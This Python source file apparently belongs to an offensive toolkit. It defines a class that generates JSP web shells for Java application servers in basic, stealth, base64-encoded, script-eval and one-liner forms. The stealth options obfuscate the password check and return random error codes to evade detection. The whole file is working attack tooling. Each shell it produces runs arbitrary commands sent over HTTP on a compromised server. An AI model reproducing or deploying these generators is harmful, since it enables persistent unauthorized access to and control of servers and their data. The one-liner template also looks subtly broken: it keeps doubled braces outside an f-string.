"""
JSP (Java Server Pages) web shell generator with obfuscation.

Generates Java shells for Tomcat, JBoss, WebLogic, etc.
"""

import base64
import random

from .base_generator import BaseShellGenerator


class JSPShellGenerator(BaseShellGenerator):
    """Generate JSP web shells."""

    def get_language_name(self) -> str:
        return "JSP/Java"

    def get_file_extension(self) -> str:
        return ".jsp"

    def _create_password_check_java(self) -> str:
        """Create Java password verification code."""
        pass_var = self.var_names["pass"]
        hash_var = self.var_names["hash"]
        pass_hash = self._get_password_hash("md5")

        if self.obfuscation_level == 0:
            return f"""
String {hash_var} = "{pass_hash}";
if (request.getParameter("{pass_var}") == null ||
    !getMD5(request.getParameter("{pass_var}")).equals({hash_var})) {{
    return;
}}"""

        elif self.obfuscation_level == 1:
            hash_b64 = base64.b64encode(pass_hash.encode()).decode()
            return f"""
String {hash_var} = new String(java.util.Base64.getDecoder().decode("{hash_b64}"));
if (request.getParameter("{pass_var}") == null ||
    !getMD5(request.getParameter("{pass_var}")).equals({hash_var})) {{
    response.setStatus(404);
    return;
}}"""

        else:  # Advanced
            hash_method = random.choice(["MD5", "SHA1"])
            if hash_method == "SHA1":
                pass_hash = self._get_password_hash("sha1")

            hash_b64 = base64.b64encode(pass_hash.encode()).decode()
            param_b64 = base64.b64encode(pass_var.encode()).decode()

            return f"""
String {hash_var} = new String(java.util.Base64.getDecoder().decode("{hash_b64}"));
String {pass_var} = new String(java.util.Base64.getDecoder().decode("{param_b64}"));
if (request.getParameter({pass_var}) == null ||
    !get{hash_method}(request.getParameter({pass_var})).equals({hash_var})) {{
    response.setStatus(new java.util.Random().nextInt(100) + 400);
    return;
}}"""

    def _create_exec_code_java(self, shell_type: str = "basic") -> str:
        """Create Java command execution code."""
        cmd_var = self.var_names["cmd"]
        result_var = self.var_names["result"]

        if shell_type == "basic":
            return f"""
if (request.getParameter("{cmd_var}") != null) {{
    String {result_var} = executeCommand(request.getParameter("{cmd_var}"));
    out.print({result_var});
}}"""

        elif shell_type == "stealth":
            return f"""
if (request.getParameter("{cmd_var}") != null) {{
    String {result_var} = "";
    try {{
        {result_var} = executeCommand(request.getParameter("{cmd_var}"));
    }} catch (Exception e) {{
        try {{
            {result_var} = executeRuntime(request.getParameter("{cmd_var}"));
        }} catch (Exception ex) {{ }}
    }}
    out.print({result_var});
}}"""

        elif shell_type == "advanced":
            return f"""
if (request.getParameter("{cmd_var}") != null) {{
    String cmd = new String(java.util.Base64.getDecoder().decode(request.getParameter("{cmd_var}")));
    String {result_var} = executeCommand(cmd);
    out.print(java.util.Base64.getEncoder().encodeToString({result_var}.getBytes()));
}}"""

        return ""

    def generate_basic_shell(self) -> str:
        """Generate a basic JSP shell."""
        pass_check = self._create_password_check_java()
        exec_code = self._create_exec_code_java("basic")

        shell = f"""<%@ page import="java.io.*" %>
<%@ page import="java.security.*" %>

<%!
String getMD5(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("MD5");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}

String executeCommand(String cmd) {{
    StringBuilder output = new StringBuilder();
    try {{
        String osName = System.getProperty("os.name");
        Process proc;
        if (osName.contains("Windows")) {{
            proc = Runtime.getRuntime().exec(new String[]{{"cmd.exe", "/c", cmd}});
        }} else {{
            proc = Runtime.getRuntime().exec(new String[]{{"sh", "-c", cmd}});
        }}
        BufferedReader reader = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        String line;
        while ((line = reader.readLine()) != null) {{
            output.append(line).append("\\n");
        }}
        proc.waitFor();
    }} catch (Exception e) {{
        output.append(e.getMessage());
    }}
    return output.toString();
}}
%>

<%
{pass_check}
{exec_code}
%>"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate a stealth JSP shell."""
        pass_check = self._create_password_check_java()
        exec_code = self._create_exec_code_java("stealth")

        shell = f"""<%@ page import="java.io.*" %>
<%@ page import="java.security.*" %>

<%!
String getMD5(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("MD5");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}

String getSHA1(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("SHA-1");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}

String executeCommand(String cmd) {{
    StringBuilder output = new StringBuilder();
    try {{
        String osName = System.getProperty("os.name");
        ProcessBuilder pb;
        if (osName.contains("Windows")) {{
            pb = new ProcessBuilder("cmd.exe", "/c", cmd);
        }} else {{
            pb = new ProcessBuilder("sh", "-c", cmd);
        }}
        pb.redirectErrorStream(true);
        Process proc = pb.start();
        BufferedReader reader = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        String line;
        while ((line = reader.readLine()) != null) {{
            output.append(line).append("\\n");
        }}
        proc.waitFor();
    }} catch (Exception e) {{
        output.append(e.getMessage());
    }}
    return output.toString();
}}

String executeRuntime(String cmd) {{
    StringBuilder output = new StringBuilder();
    try {{
        Process proc = Runtime.getRuntime().exec(cmd);
        BufferedReader reader = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        String line;
        while ((line = reader.readLine()) != null) {{
            output.append(line).append("\\n");
        }}
        proc.waitFor();
    }} catch (Exception e) {{
        output.append(e.getMessage());
    }}
    return output.toString();
}}
%>

<%
{pass_check}
{exec_code}
%>"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced JSP shell with encoding."""
        pass_check = self._create_password_check_java()
        exec_code = self._create_exec_code_java("advanced")

        shell = f"""<%@ page import="java.io.*" %>
<%@ page import="java.security.*" %>
<%@ page import="java.util.Base64" %>

<%!
String getMD5(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("MD5");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}

String getSHA1(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("SHA-1");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}

String executeCommand(String cmd) {{
    StringBuilder output = new StringBuilder();
    try {{
        String osName = System.getProperty("os.name");
        ProcessBuilder pb;
        if (osName.contains("Windows")) {{
            pb = new ProcessBuilder("cmd.exe", "/c", cmd);
        }} else {{
            pb = new ProcessBuilder("sh", "-c", cmd);
        }}
        pb.redirectErrorStream(true);
        Process proc = pb.start();
        BufferedReader reader = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        String line;
        while ((line = reader.readLine()) != null) {{
            output.append(line).append("\\n");
        }}
        proc.waitFor();
    }} catch (Exception e) {{
        output.append(e.getMessage());
    }}
    return output.toString();
}}
%>

<%
{pass_check}
{exec_code}
%>"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based JSP shell (Java code execution)."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        shell = f"""<%@ page import="javax.tools.*" %>
<%@ page import="java.io.*" %>
<%@ page import="java.net.*" %>
<%@ page import="java.security.*" %>

<%!
String getMD5(String input) {{
    try {{
        MessageDigest md = MessageDigest.getInstance("MD5");
        byte[] bytes = md.digest(input.getBytes());
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) {{
            sb.append(String.format("%02x", b));
        }}
        return sb.toString();
    }} catch (Exception e) {{
        return "";
    }}
}}
%>

<%
if (request.getParameter("{pass_var}") == null ||
    !getMD5(request.getParameter("{pass_var}")).equals("{pass_hash}")) {{
    return;
}}

if (request.getParameter("{cmd_var}") != null) {{
    try {{
        // Execute Java code dynamically
        javax.script.ScriptEngineManager manager = new javax.script.ScriptEngineManager();
        javax.script.ScriptEngine engine = manager.getEngineByName("JavaScript");
        Object result = engine.eval(request.getParameter("{cmd_var}"));
        if (result != null) {{
            out.print(result.toString());
        }}
    }} catch (Exception e) {{
        out.print(e.getMessage());
    }}
}}
%>"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate one-liner JSP shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        # Use raw string to avoid f-string brace issues
        return (
            '''<%@ page import="java.io.*,java.security.*" %><% if(request.getParameter("'''
            + pass_var
            + '''")!=null){{Process p=Runtime.getRuntime().exec(System.getProperty("os.name").contains("Windows")?new String[]{{"cmd.exe","/c",request.getParameter("'''
            + cmd_var
            + '''")}}:new String[]{{"sh","-c",request.getParameter("'''
            + cmd_var
            + """")}});BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=r.readLine())!=null)out.println(l);}} %>"""
        )
